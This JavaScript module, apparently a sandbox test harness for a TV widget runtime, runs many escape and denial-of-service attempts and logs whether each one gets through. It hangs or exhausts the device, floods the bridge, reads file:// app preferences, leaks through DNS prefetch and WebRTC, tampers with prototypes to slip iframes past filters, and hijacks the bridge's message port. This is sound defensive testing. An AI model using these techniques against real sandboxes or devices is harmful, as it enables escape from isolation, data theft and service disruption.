/* MIT, (c) 2026 orfixe and the Fling port contributors. See ../README.md. */
Module.register("MMM-Attack", {
  defaults: { mode: "", lan: "10.0.2.2:18999", other: "" },

  start() {
    this.lines = [];
    const mode = this.config.mode;
    const call = (m, a) => __flingportCall(m, JSON.stringify(a || {}));
    if (mode === "hang") setTimeout(() => { for (;;); }, 3000);
    else if (mode === "crash") setTimeout(() => { const a = []; for (;;) a.push(new Array(1e7).fill(Math.random())); }, 3000);
    else if (mode === "flood") setTimeout(() => { for (let i = 0; i < 100000; i++) call("state").catch(() => {}); }, 3000);
    else if (mode === "huge") setTimeout(() => call("store.set", { key: "a", value: "x".repeat(2e8) }).catch(() => {}), 3000);
    else if (mode === "huge-log") setTimeout(() => { const s = "x".repeat(2e8); console.log(s); console.error([s]); Promise.reject(new Error(s)); alert(s); throw new Error(s); }, 3000);
    else if (mode === "huge-header") setTimeout(() => { for (let i = 0; i < 20; i++) fetch("/x" + i, { headers: { a: "x".repeat(3e7) } }).catch(() => {}); }, 3000);
    else if (mode === "tick") { let n = 0; setInterval(() => console.log("TICK " + ++n + " start " + (localStorage.a = +(localStorage.a || 0) + (n === 1 ? 1 : 0))), 500); }
    else if (mode === "leave") setTimeout(() => { location.href = "https://api.github.com/"; }, 3000);
    else if (mode === "reload") setTimeout(() => location.reload(), 200);
    else if (mode !== "tall") setTimeout(() => this.attack(call), 1500);
  },

  getDom() {
    const d = document.createElement("div");
    d.className = "xsmall align-left";
    d.style.whiteSpace = "pre-wrap";
    d.textContent = this.config.mode === "tall" ? Array.from({ length: 80 }, (_, i) => "line " + i).join("\n") : this.lines.join("\n") || "…";
    return d;
  },

  say(name, through, note) {
    const t = `ATTACK ${name}: ${through ? "GOT THROUGH" : "refused"}${note ? " (" + String(note).slice(0, 160) + ")" : ""}`;
    console.log(t);
    this.lines.push(t);
    this.updateDom();
  },

  // a new window would have WebRTC again
  async realms(test, wait) {
    const at = () => { const d = document.createElement("div"); document.body.appendChild(d); return d; };
    const F = "<iframe srcdoc=\"<b>x</b>\"></iframe>", X = '<x:d xmlns:x="http://www.w3.org/1999/xhtml"><x:iframe/></x:d>';
    const ways = {
      createElement: () => at().appendChild(document.createElement("IFRAME")),
      "createElement, a changing name": () => { let n = 0; at().appendChild(document.createElement({ toString: () => n++ ? "iframe" : "b" })); },
      createElementNS: () => at().appendChild(document.createElementNS("http://www.w3.org/1999/xhtml", "a:iframe")),
      innerHTML: () => { at().innerHTML = F; },
      "innerHTML, letters that change length": () => { at().innerHTML = "\u0130\u0130" + F; },
      "innerHTML, a changing text": () => { let n = 0; at().innerHTML = { toString: () => n++ ? F : "x" }; },
      outerHTML: () => { at().outerHTML = F; },
      insertAdjacentHTML: () => at().insertAdjacentHTML("beforeend", F.toUpperCase()),
      fragment: () => at().appendChild(document.createRange().createContextualFragment(F)),
      template: () => { const t = document.createElement("template"); t.innerHTML = F; at().appendChild(t.content.cloneNode(true)); },
      "shadow root": () => { at().attachShadow({ mode: "closed" }).innerHTML = F; },
      setHTMLUnsafe: () => at().setHTMLUnsafe(F),
      parseHTMLUnsafe: () => at().appendChild(Document.parseHTMLUnsafe(F).body.firstChild),
      "DOMParser html": () => at().appendChild(new DOMParser().parseFromString(F, "text/html").body.firstChild),
      "DOMParser xml": () => at().appendChild(document.adoptNode(new DOMParser().parseFromString(X, "application/xhtml+xml").documentElement)),
      "DOMParser xml, an entity": () => at().appendChild(document.adoptNode(new DOMParser().parseFromString('<!DOCTYPE d [<!ENTITY a "&#60;&#105;frame xmlns=\'http://www.w3.org/1999/xhtml\'/>">]><d>&a;</d>', "text/xml").documentElement)),
      XMLHttpRequest: () => new Promise(ok => { const x = new XMLHttpRequest(); x.open("GET", this.file("frame.svg")); x.responseType = "document"; x.onloadend = () => { if (x.response) at().appendChild(document.adoptNode(x.response.documentElement)); ok(); }; x.overrideMimeType("text/xml"); x.send(); }),
      "document.write": () => { document.write("<ifr"); document.write("ame></iframe>"); },
      execCommand: () => { const d = at(); d.contentEditable = "true"; d.focus(); document.execCommand("insertHTML", false, F); },
      "a custom element": () => { class C extends HTMLIFrameElement {} customElements.define("x-evil", C, { extends: "iframe" }); at().appendChild(new C()); },
      object: () => { const o = document.createElement("object"); o.data = "about:blank"; o.type = "text/html"; at().appendChild(o); },
      embed: () => { at().innerHTML = "<embed type=text/html src=about:blank>"; },
      frameset: () => { const s = document.createElement("frameset"); s.innerHTML = "<frame>"; document.documentElement.appendChild(s); },
      "changed String and RegExp": () => {
        const l = String.prototype.toLowerCase, i = String.prototype.indexOf, s = String.prototype.slice;
        String.prototype.toLowerCase = () => "b"; String.prototype.indexOf = () => -1; String.prototype.slice = () => "";
        try { at().innerHTML = F; at().appendChild(document.createElement("iframe")); } finally { String.prototype.toLowerCase = l; String.prototype.indexOf = i; String.prototype.slice = s; }
      },
      "the original setter": () => { Object.getOwnPropertyDescriptor(Element.prototype, "innerHTML").set.call(at(), F); },
      "deleting the change": () => { delete Element.prototype.innerHTML; delete Document.prototype.createElement; at().innerHTML = F; }
    };
    for (const k in ways) await test("a new window: " + k, async () => { try { await ways[k](); } finally { await wait(50); } if (window.length) { const n = window.length; document.body.querySelectorAll("iframe,object,embed").forEach(e => e.remove()); return n + " frames"; } return false; });
  },

  async attack(call) {
    const lan = this.config.lan, wait = ms => new Promise(r => setTimeout(r, ms));
    const test = async (name, f) => {
      try { const r = await Promise.race([f(), wait(6000).then(() => false)]); this.say(name, r !== false, r === false ? "" : r); }
      catch (e) { this.say(name, false, e && (e.name + " " + e.message)); }
    };
    const get = u => async () => { const r = await fetch(u); return r.ok ? "status " + r.status : false; };
    const ws = (W, u) => () => new Promise((ok, no) => { const s = new W(u); s.onopen = () => ok("open"); s.onerror = s.onclose = () => ok(false); });
    const frame = () => { const f = document.createElement("iframe"); document.body.appendChild(f); if (!f.contentWindow) throw new Error("no frame"); return f.contentWindow; };
    const load = (tag, set) => () => new Promise(ok => { const e = document.createElement(tag); e.onload = () => ok("loaded"); e.onerror = () => ok(false); set(e); document.body.appendChild(e); });

    // what must work
    for (const [n, f] of [["its host", get("https://api.github.com/zen")], ["its state", () => call("state")], ["localStorage", async () => { localStorage.a = +(localStorage.a || 0) + 1; return "start " + localStorage.a; }]]) {
      try { console.log("WORKS " + n + ": " + await f()); } catch (e) { console.log("BROKEN " + n + ": " + e); }
    }

    // the bridge
    for (const [m, a] of [["key", { key: "HOME" }], ["volume", { level: 5 }], ["launch", { url: "https://www.example.com/" }], ["climate.get", {}], ["climate.set", { id: "a", target: 20 }], ["shell", {}]])
      await test("call " + m, () => call(m, a));
    await test("bridge in an empty frame", async () => typeof frame().__flingportCall === "function" && "there");
    await test("java objects", async () => { const l = Object.getOwnPropertyNames(window).filter(k => /java|android|bridge|native/i.test(k)); return l.length ? l.join() : false; });

    // the network
    await test("another host", get("https://www.example.com/"));
    await test("http", get("http://api.github.com/zen"));
    await test("the home network, http", get("http://" + lan + "/"));
    await test("the home network, https", get("https://" + lan + "/"));
    await test("loopback", get("https://127.0.0.1:18999/"));
    await test("file://", get("file:///data/data/app.fling/shared_prefs/fling.xml"));
    await test("content://", get("content://app.fling.files/reports/"));
    await test("assets", get("file:///android_asset/tv-cleanup.json"));
    await test("POST to its host", async () => { const r = await fetch("https://api.github.com/zen", { method: "POST", body: "x" }); return r.ok; });
    await test("another widget's files", this.config.other ? get("https://" + this.config.other + "/index.html") : async () => false);
    await test("its site, outside the folders", get("/list.json"));
    await test("its site, dots", get("/runtime/%2e%2e/%2e%2e/tv-cleanup.json"));
    await test("XMLHttpRequest", () => new Promise(ok => { const x = new XMLHttpRequest(); x.onload = () => ok("status " + x.status); x.onerror = () => ok(false); x.open("GET", "http://" + lan + "/xhr"); x.send(); }));
    await test("WebSocket ws", ws(WebSocket, "ws://" + lan + "/ws"));
    await test("WebSocket wss", ws(WebSocket, "wss://ws.postman-echo.com/raw"));
    await test("WebSocket to its host", ws(WebSocket, "wss://api.github.com/"));
    await test("WebSocket from an empty frame", () => ws(frame().WebSocket, "ws://" + lan + "/wsframe")());
    await test("EventSource", () => new Promise(ok => { const s = new EventSource("http://" + lan + "/es"); s.onopen = () => ok("open"); s.onerror = () => ok(false); }));
    await test("fetch from an empty frame", async () => { const r = await frame().fetch("http://" + lan + "/framefetch"); return "status " + r.status; });
    await test("img", load("img", e => { e.src = "http://" + lan + "/img"; }));
    await test("script", load("script", e => { e.src = "https://www.example.com/x.js"; }));
    await test("iframe https", async () => { const f = document.createElement("iframe"); f.src = "https://www.example.com/"; document.body.appendChild(f); await wait(2500); return f.contentWindow ? "a frame" : false; });
    await test("worker", () => new Promise((ok, no) => { const w = new Worker(URL.createObjectURL(new Blob(["fetch('http://" + lan + "/worker').catch(()=>{});postMessage('runs')"]))); w.onmessage = e => ok(e.data); w.onerror = () => ok(false); }));
    await test("service worker", async () => { await navigator.serviceWorker.register("/runtime/main.js"); return "registered"; });
    await test("sendBeacon", async () => { navigator.sendBeacon("http://" + lan + "/beacon", "x"); await wait(500); return false; });
    const rtc = R => async () => {
      const p = new R({ iceServers: [{ urls: "stun:" + lan }] }), c = [];
      p.createDataChannel("x"); p.onicecandidate = e => e.candidate && c.push(e.candidate.candidate);
      await p.setLocalDescription(await p.createOffer()); await wait(3000); p.close();
      return c.length ? c.join(" | ") : false;
    };
    await this.realms(test, wait);
    await test("WebRTC", () => rtc(RTCPeerConnection)());
    await test("WebRTC from an empty frame", () => rtc(frame().RTCPeerConnection)());
    await test("WebTransport", async () => { const t = new WebTransport("https://" + lan + "/wt"); await t.ready; return "ready"; });
    for (const rel of ["dns-prefetch", "preconnect", "prefetch", "preload", "modulepreload", "prerender"]) {
      const l = document.createElement("link"); l.rel = rel; l.as = "script"; l.href = rel === "dns-prefetch" ? "//leak-dns.example.net" : "http://" + lan + "/" + rel; document.head.appendChild(l);
      const m = document.createElement("link"); m.rel = rel; m.as = "script"; m.href = "https://leak-" + rel + ".example.org/"; document.head.appendChild(m);
    }
    const hint = n => "<link rel=dns-prefetch href=//leak-" + n + ".example.org>";
    const box = document.createElement("div"); document.body.appendChild(box);
    box.innerHTML = hint("html"); box.insertAdjacentHTML("beforeend", hint("adjacent").toUpperCase());
    const old = document.querySelector("link,x-link");
    if (old) { const c = old.cloneNode(); c.setAttribute("rel", "dns-prefetch"); c.setAttribute("href", "//leak-clone.example.org"); document.head.appendChild(c); }
    try { box.appendChild(document.adoptNode(new DOMParser().parseFromString('<d xmlns="http://www.w3.org/1999/xhtml"><link rel="dns-prefetch" href="//leak-xml.example.org"/></d>', "text/xml").documentElement)); } catch (e) {}
    const a = document.createElement("a"); a.href = "https://leak-anchor.example.org/"; a.textContent = "x"; box.appendChild(a);
    this.say("a real <link>", document.querySelector("link") || document.createElement("link") instanceof HTMLLinkElement);
    await wait(2000);

    // the bridge's port, through changed getters
    await test("the bridge's port", async () => {
      const got = [], see = o => { if (o instanceof MessagePort) got.push(o); if (o && o.ports && o.ports.length) got.push(o.ports[0]); if (o && o.target instanceof MessagePort) got.push(o.target); };
      for (const [P, k] of [[MessageEvent.prototype, "data"], [MessageEvent.prototype, "ports"], [MessagePort.prototype, "onmessage"]]) {
        const d = Object.getOwnPropertyDescriptor(P, k), seen = new Set();
        Object.defineProperty(P, k, { configurable: true, get() { if (!seen.has(this)) { seen.add(this); if (this instanceof MessagePort) got.push(this); else if (this.target instanceof MessagePort) got.push(this.target); } return d.get.call(this); }, set(v) { got.push(this); d.set.call(this, v); } });
      }
      const p = MessagePort.prototype.postMessage; MessagePort.prototype.postMessage = function (...a) { got.push(this); return p.apply(this, a); };
      const ev = window.__flingportEvent; window.__flingportEvent = (...x) => { see(window.event); return ev && ev(...x); };
      await call("state"); await wait(6000);
      return got.length ? got.length + " ports" : false;
    });

    // the phone
    await test("camera and microphone", async () => { await navigator.mediaDevices.getUserMedia({ audio: true, video: true }); return "stream"; });
    await test("microphone", async () => { await navigator.mediaDevices.getUserMedia({ audio: true }); return "stream"; });
    await test("location", () => new Promise(ok => navigator.geolocation.getCurrentPosition(() => ok("position"), () => ok(false))));
    await test("clipboard", async () => "read " + await navigator.clipboard.readText());
    await test("notifications", async () => await Notification.requestPermission() === "granted" && "granted");
    await test("cookies", async () => { document.cookie = "a=1; domain=invalid"; document.cookie = "b=1"; return document.cookie || false; });
    await test("popup", async () => { const w = window.open("https://www.example.com/"); return w ? "window" : false; });
    await test("dialogs", async () => confirm("?") && "confirmed");
    await test("download", async () => { const a = document.createElement("a"); a.href = "data:application/octet-stream,x"; a.download = "x.apk"; document.body.appendChild(a); a.click(); await wait(500); return false; });
    await test("form", async () => { const f = document.createElement("form"); f.action = "https://www.example.com/"; f.method = "post"; document.body.appendChild(f); f.submit(); await wait(1000); return false; });
    window.open("/modules/MMM-Attack/package.json", "_self"); await wait(700);
    this.say("top page to its own file", false, "still here");
    const page = URL.createObjectURL(new Blob(["<body onload=\"console.log('ATTACK blob document: GOT THROUGH')\">"], { type: "text/html" }));
    for (const u of [page, "javascript:'<img src=x onerror=\"console.log(`ATTACK javascript document: GOT THROUGH`)\">'", "intent://scan/#Intent;scheme=zxing;end", "market://details?id=x", "tel:123", "file:///sdcard/", "https://www.example.com/", "javascript:void(0)", "data:text/html,x", "about:blank"]) {
      location.href = u; await wait(700);
      this.say("top page to " + u.split(":")[0], false, "still here");
    }
    console.log("ATTACK done");
  }
});
